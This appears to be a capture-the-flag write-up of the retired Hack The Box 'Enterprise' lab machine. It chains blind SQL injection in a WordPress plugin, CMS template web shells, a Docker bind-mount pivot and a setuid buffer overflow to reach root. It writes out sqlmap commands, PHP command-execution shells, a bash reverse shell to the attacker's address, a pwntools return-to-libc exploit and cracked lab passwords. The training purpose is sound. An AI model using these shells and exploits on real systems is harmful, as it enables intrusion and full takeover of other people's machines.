---
title: "Hack The Box — Enterprise"
summary: "Enterprise chains blind SQL injection in a WordPress plugin, CMS credential recovery, a Docker-to-host pivot, and a SUID LCARS overflow into root access."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2026-12-08
publishedAt: 2026-12-08
tags:
  - enumeration
  - wordpress
  - joomla
  - sql-injection
  - boolean-blind-sqli
  - password-hash-cracking
  - docker
  - bind-mount
  - suid
  - buffer-overflow
  - ret2libc
  - privilege-escalation
tools:
  - Nmap
  - curl
  - sqlmap
  - John the Ripper
  - netcat
  - ltrace
  - GDB
  - pwntools
cves: []
htbUrl: "https://www.hackthebox.com/machines/enterprise"
cover: "/images/writeups/hackthebox/machines/enterprise/cover.png"
coverAlt: "Enterprise machine artwork showing a cybernetic officer inside an orange circular frame"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box lab. [Hack The Box identifies Enterprise as a retired Machine](https://www.hackthebox.com/machines/enterprise). Flag values and VPN addresses are omitted. The credentials shown below belong to this retired lab and are included to make the attack path reproducible.

## Executive summary

Enterprise exposes WordPress, Joomla, an Apache file directory, and a custom LCARS service. A downloadable WordPress plugin reveals a SQL injection. Because its PHP endpoint tries to print a `mysqli_result` object, successful and failed SQL statements produce different errors; this makes Boolean-blind extraction possible. A private WordPress post contains passwords that match the WordPress and Joomla user hashes. Editing each CMS template gives a shell inside its Docker container. The Joomla container has a writable directory mounted from the host, allowing a PHP file to be placed where the host's Apache serves it. On the host, a setuid-root `lcars` binary accepts an unbounded security override. A 32-bit return-to-libc payload turns that overflow into a root shell.

## Target information

| Item | Value |
| --- | --- |
| Target | Enterprise |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Linux |
| Publication policy | [Retired, confirmed by Hack The Box](https://www.hackthebox.com/machines/enterprise) |
| Solved | 8 December 2026 |
| Main weaknesses | SQL injection, exposed credentials, writable host bind mount, setuid buffer overflow |

Start your retired Enterprise instance and connect Kali to the HTB VPN. Use the IP assigned to your own instance:

```bash
TARGET_IP='<YOUR_HTB_TARGET_IP>'
echo "$TARGET_IP enterprise.htb" | sudo tee -a /etc/hosts
```

## Enumeration

### Map the services

A full TCP scan and follow-up HTTP checks identify the relevant surfaces:

```bash
nmap -sCV -p- "$TARGET_IP"
curl -sI http://enterprise.htb/
curl -sI http://enterprise.htb:8080/
curl -skI https://enterprise.htb/
```

| Port | Finding | Why it matters |
| --- | --- | --- |
| 22 | SSH | No credentials at this stage. |
| 80 | WordPress 4.8.1 | Contains the custom `lcars` plugin. |
| 443 | Apache and `/files/` | Serves downloadable files; later becomes the host pivot. |
| 8080 | Joomla 3.7.5 | A separate CMS in another container. |
| 32812 | LCARS text service | Exposes the same program later found setuid on the host. |

Joomla's version is visible in `/administrator/manifests/files/joomla.xml`. Searching only for a generic Joomla 3.7.5 exploit is less useful than finding the custom component exposed by WordPress and `/files/`.

### Download and inspect the LCARS plugin

The HTTPS file listing exposes `lcars.zip`:

```bash
curl -sk https://enterprise.htb/files/ | grep -i lcars
curl -fskL -o lcars.zip https://enterprise.htb/files/lcars.zip
unzip -l lcars.zip
unzip -p lcars.zip lcars/lcars_db.php
```

The archive contains `lcars.php`, `lcars_db.php`, and `lcars_dbpost.php`. The important part of `lcars_db.php` is:

```php
if (isset($_GET['query'])) {
    $query = $_GET['query'];
    $sql = "SELECT ID FROM wp_posts WHERE post_name = $query";
    $result = $db->query($sql);
    echo $result;
}
```

`query` is inserted into SQL without a prepared statement. It is a **GET** parameter of `lcars_db.php`; sending POST data to `lcars.php` does not exercise this code. `lcars_dbpost.php` casts its own `query` parameter to an integer, so the two endpoints should not be confused.

### Turn PHP errors into a Boolean oracle

A normal `?query=1` returns HTTP 200 with a PHP *Object of class mysqli_result could not be converted to string* fatal error. A deliberately invalid scalar subquery instead raises *Subquery returns more than 1 row*. The response status stays 200, but the body changes:

```bash
URL='http://enterprise.htb/wp-content/plugins/lcars/lcars_db.php'

for condition in '1=1' '1=2'; do
  payload="(SELECT CASE WHEN ($condition) THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)"
  printf '%-5s ' "$condition"
  curl -sS -G --data-urlencode "query=$payload" \
    -o /dev/null -w 'HTTP %{http_code}, %{size_download} bytes\n' "$URL"
done
```

In this run, the true case was **187 bytes** and the false case **176 bytes**. The meaningful signal is the PHP error text, not HTTP status or an artificial time delay. Tell sqlmap to use the fatal-error string as its true marker:

```bash
sqlmap -u "$URL?query=1" -p query --dbms=mysql \
  --technique=B --string='Catchable fatal error' \
  --batch --timeout=8 --retries=0 --dbs
```

This confirmed MySQL and found, among others, `wordpress` and `joomladb`. Query only the tables needed for the path:

```bash
sqlmap -u "$URL?query=1" -p query --dbms=mysql \
  --technique=B --string='Catchable fatal error' --batch \
  -D wordpress -T wp_users -C user_login,user_pass --dump

sqlmap -u "$URL?query=1" -p query --dbms=mysql \
  --technique=B --string='Catchable fatal error' --batch \
  -D wordpress -T wp_posts -C ID,post_title,post_content \
  --where="post_title='Passwords' AND post_type='post'" --dump

sqlmap -u "$URL?query=1" -p query --dbms=mysql \
  --technique=B --string='Catchable fatal error' --batch \
  -D joomladb -T edz2g_users -C username,password --dump
```

The private WordPress post titled **Passwords** holds four candidate passwords. Testing them against the extracted hashes with John the Ripper gives these retired-lab credentials:

| Application | Username | Password |
| --- | --- | --- |
| WordPress | `william.riker` | `u*Z14ru0p#ttj83zS6` |
| Joomla | `Guinan` | `ZxJyhGem4k338S2Y` |
| Joomla | `geordi.la.forge` | `ZD3YxfnSjezg67JZ` |

The WordPress hash uses `phpass`; the Joomla hashes use `bcrypt`. Save the four lines from the **Passwords** post as `candidates.txt`. Convert sqlmap's CSV dumps to John's input formats:

```bash
python3 - <<'PY'
import csv
from pathlib import Path

dump = Path.home() / '.local/share/sqlmap/output/enterprise.htb/dump'
with (dump / 'wordpress/wp_users.csv').open(newline='') as source:
    user = next(csv.DictReader(source))
Path('wp.hash').write_text(user['user_pass'] + '\n')

with (dump / 'joomladb/edz2g_users.csv').open(newline='') as source:
    rows = csv.DictReader(source)
    Path('joomla.hash').write_text(''.join(
        f"{user['username']}:{user['password']}\n" for user in rows
    ))
PY

john --format=phpass --wordlist=candidates.txt wp.hash
john --format=bcrypt --wordlist=candidates.txt joomla.hash
john --show --format=phpass wp.hash
john --show --format=bcrypt joomla.hash
```

The `geordi.la.forge` account has the Joomla permissions needed for template editing.

## Initial access

### WordPress shell and the Holodeck clue

Sign in at `/wp-admin/` as `william.riker`. In **Appearance → Editor**, edit the active Twenty Seventeen theme's `404.php` and add a small command handler:

```php
<?php if (isset($_GET['cmd'])) { system(stripslashes($_GET['cmd'])); exit; } ?>
```

Request a missing post so WordPress renders that template:

```bash
curl -sG --data-urlencode 'cmd=id' 'http://enterprise.htb/?p=999999'
```

It returns `uid=33(www-data)`. `stripslashes()` is significant here: the editor had escaped quotes in the submitted command, which broke the first reverse-shell attempt. A shell from this application lands inside a Docker container; its `/home/user.txt` contains a **Holodeck hint**, not the machine's user flag. Check `hostname` and `/proc/1/cgroup` before assuming the container is the host.

### Joomla shell and writable host mount

Sign in to `http://enterprise.htb:8080/administrator/` as `geordi.la.forge`. Edit the Protostar template's `error.php` with the same command handler. A nonexistent route invokes it:

```bash
curl -sG --data-urlencode 'cmd=id' \
  'http://enterprise.htb:8080/index.php/notfound-12345'
```

This again returns `www-data`, now in the **Joomla** container. Obtain a shell if needed, then inspect its file mount:

```bash
mount | grep '/var/www/html/files'
ls -ld /var/www/html/files
```

The directory is writable by `www-data` and backed by `/dev/mapper/enterprise--vg-root`. Write a PHP handler into that shared directory from the Joomla shell:

```bash
printf '%s\n' '<?php if (isset($_GET["cmd"])) { system(stripslashes($_GET["cmd"])); exit; } ?>' \
  > /var/www/html/files/pivot.php
```

The host's HTTPS Apache serves the same directory. Check which machine executes the new file:

```bash
curl -skG --data-urlencode 'cmd=hostname' \
  'https://enterprise.htb/files/pivot.php'
curl -skG --data-urlencode 'cmd=id' \
  'https://enterprise.htb/files/pivot.php'
```

The hostname is `enterprise.htb`, rather than either container ID. For an interactive host shell, start `nc -lvnp 6666` in one Kali terminal and send a callback from another, replacing the address with your current VPN interface address:

```bash
LHOST='<YOUR_TUN0_IP>'
curl -skG \
  --data-urlencode "cmd=/bin/bash -c 'bash -i >& /dev/tcp/$LHOST/6666 0>&1' 2>&1" \
  'https://enterprise.htb/files/pivot.php'
```

The shell prompt now reads `www-data@enterprise`. The actual user flag is under `/home/jeanlucpicard/user.txt`; its value is intentionally omitted.

## Privilege escalation

### Inspect the setuid LCARS binary

On the host, enumerate setuid files and inspect the unusual one:

```bash
find / -xdev -type f -perm -4000 2>/dev/null | grep lcars
ls -l /bin/lcars
file /bin/lcars
```

`/bin/lcars` is root-owned, setuid, and a 32-bit ELF. Its source is not required: tracing a deliberately wrong access code reveals the comparison:

```bash
printf 'AAAA\n' | ltrace -s 100 /bin/lcars 2>&1 | grep strcmp
# strcmp("AAAA\n", "picarda1")
```

The access code is `picarda1`. Under `ltrace`, `setresuid(0,0,0)` fails because tracing a setuid program changes its privilege behavior. Run the program **without** `ltrace` for exploitation. Enter the code, choose menu option **4 — Security**, and observe the `Enter Security Override:` prompt.

The `disableForcefields` path reads the override with an unbounded `%s` into a roughly 204-byte stack buffer. A 250-byte input crashes the process. For this binary, the saved return address is reached after **212 bytes**; the successful exploit below confirms that offset. [0xdf's independent analysis](https://0xdf.gitlab.io/2021/06/16/htb-enterprise.html) also documents the same function and offset.

### Build a return-to-libc payload

`checksec` reports no stack canary, disabled NX, and enabled PIE. On this host, ASLR is disabled, so libc addresses are stable:

```bash
cat /proc/sys/kernel/randomize_va_space
# 0
ldd /bin/lcars | grep libc
# libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0xf7e32000)
```

Find the actual addresses on **your** instance. GDB is used only to inspect memory; it is not the privileged execution used for the exploit:

```bash
gdb -q -batch \
  -ex 'break main' -ex run \
  -ex 'p system' -ex 'p exit' \
  -ex 'find 0xf7e32000,+5000000,"sh"' \
  /bin/lcars
```

In this run, `system` was `0xf7e4c060`, `exit` was `0xf7e3faf0`, and a usable `sh` string was at `0xf7f6ddd5`. The tempting `sh` address `0xf7f70a14` contains byte `0x0a` in little-endian form; `%s` treats that byte as whitespace and stops reading, so choose an address without whitespace bytes.

The TCP service on port 32812 executes LCARS with the same root-privilege path. From **Kali**, use pwntools to send the access code, menu choice, and overflow. Replace the target IP and, if your libc differs, the three addresses:

```python
from pwn import *

r = remote("YOUR_HTB_TARGET_IP", 32812)
r.recvuntil(b"Enter Bridge Access Code:")
r.sendline(b"picarda1")
r.recvuntil(b"Waiting for input:")
r.sendline(b"4")
r.recvuntil(b"Enter Security Override:")

payload = b"A" * 212
payload += p32(0xf7e4c060)  # system
payload += p32(0xf7e3faf0)  # exit
payload += p32(0xf7f6ddd5)  # "sh"

r.sendline(payload)
r.interactive()
```

The return address calls `system("sh")` with the following stack word used as its return address. In the resulting shell, `whoami` returns `root` and `/root/root.txt` is readable. Its flag value is omitted.

## What did not work

- Posting guessed parameters to `lcars.php` did not reach the vulnerable endpoint. The downloaded plugin source showed that `lcars_db.php` expects **GET** `query`.
- An error-only sqlmap run (`--technique=E`) reported no injection. The observed PHP-result and SQL-error responses supported a Boolean marker, so `--technique=B --string='Catchable fatal error'` succeeded.
- A scalar `SLEEP(3)` probe took unexpectedly long because the surrounding query could evaluate it repeatedly. The error-based Boolean oracle avoided timing dependence.
- A broad dictionary attack on the WordPress hash was stopped. The private **Passwords** post supplied a small, relevant candidate list that cracked the WordPress and Joomla hashes quickly.
- The first WordPress shell stayed in a Docker container. The Joomla container's writable host mount supplied the path to the real machine.

## Attack path

1. Enumerate WordPress, Joomla, HTTPS `/files/`, and the LCARS TCP service.
2. Read the exposed plugin source and exploit its GET `query` parameter through a Boolean PHP-error oracle.
3. Extract the private password post and match its candidates to WordPress and Joomla account hashes.
4. Edit CMS templates for code execution, then write a PHP file from Joomla into its host-backed `/files/` mount.
5. Execute that file through the host's HTTPS Apache and obtain a `www-data` shell on the actual machine.
6. Overflow the setuid `lcars` security override and return to libc for a root shell.

## Lessons learned

- Read exposed source before choosing an injection technique: application errors can reveal a reliable true/false signal even when the response status never changes.
- In containerized targets, confirm the execution context and inspect mounts. A world-writable host bind mount crossed the intended container boundary here.
- Setuid programs must bound `%s` input or use a length-aware API. Removing the setuid bit, enabling stack protections and ASLR, and limiting access to the LCARS service would reduce the escalation path.

## References

- [Hack The Box — Enterprise (Retired Machine)](https://www.hackthebox.com/machines/enterprise)
- [PHP manual: `mysqli::query`](https://www.php.net/manual/en/mysqli.query.php)
- [PHP manual: prepared statements](https://www.php.net/manual/en/mysqli.quickstart.prepared-statements.php)
- [pwntools documentation: tubes and `sendline`](https://python3-pwntools.readthedocs.io/en/latest/tubes.html)
- [0xdf's Enterprise binary analysis](https://0xdf.gitlab.io/2021/06/16/htb-enterprise.html)
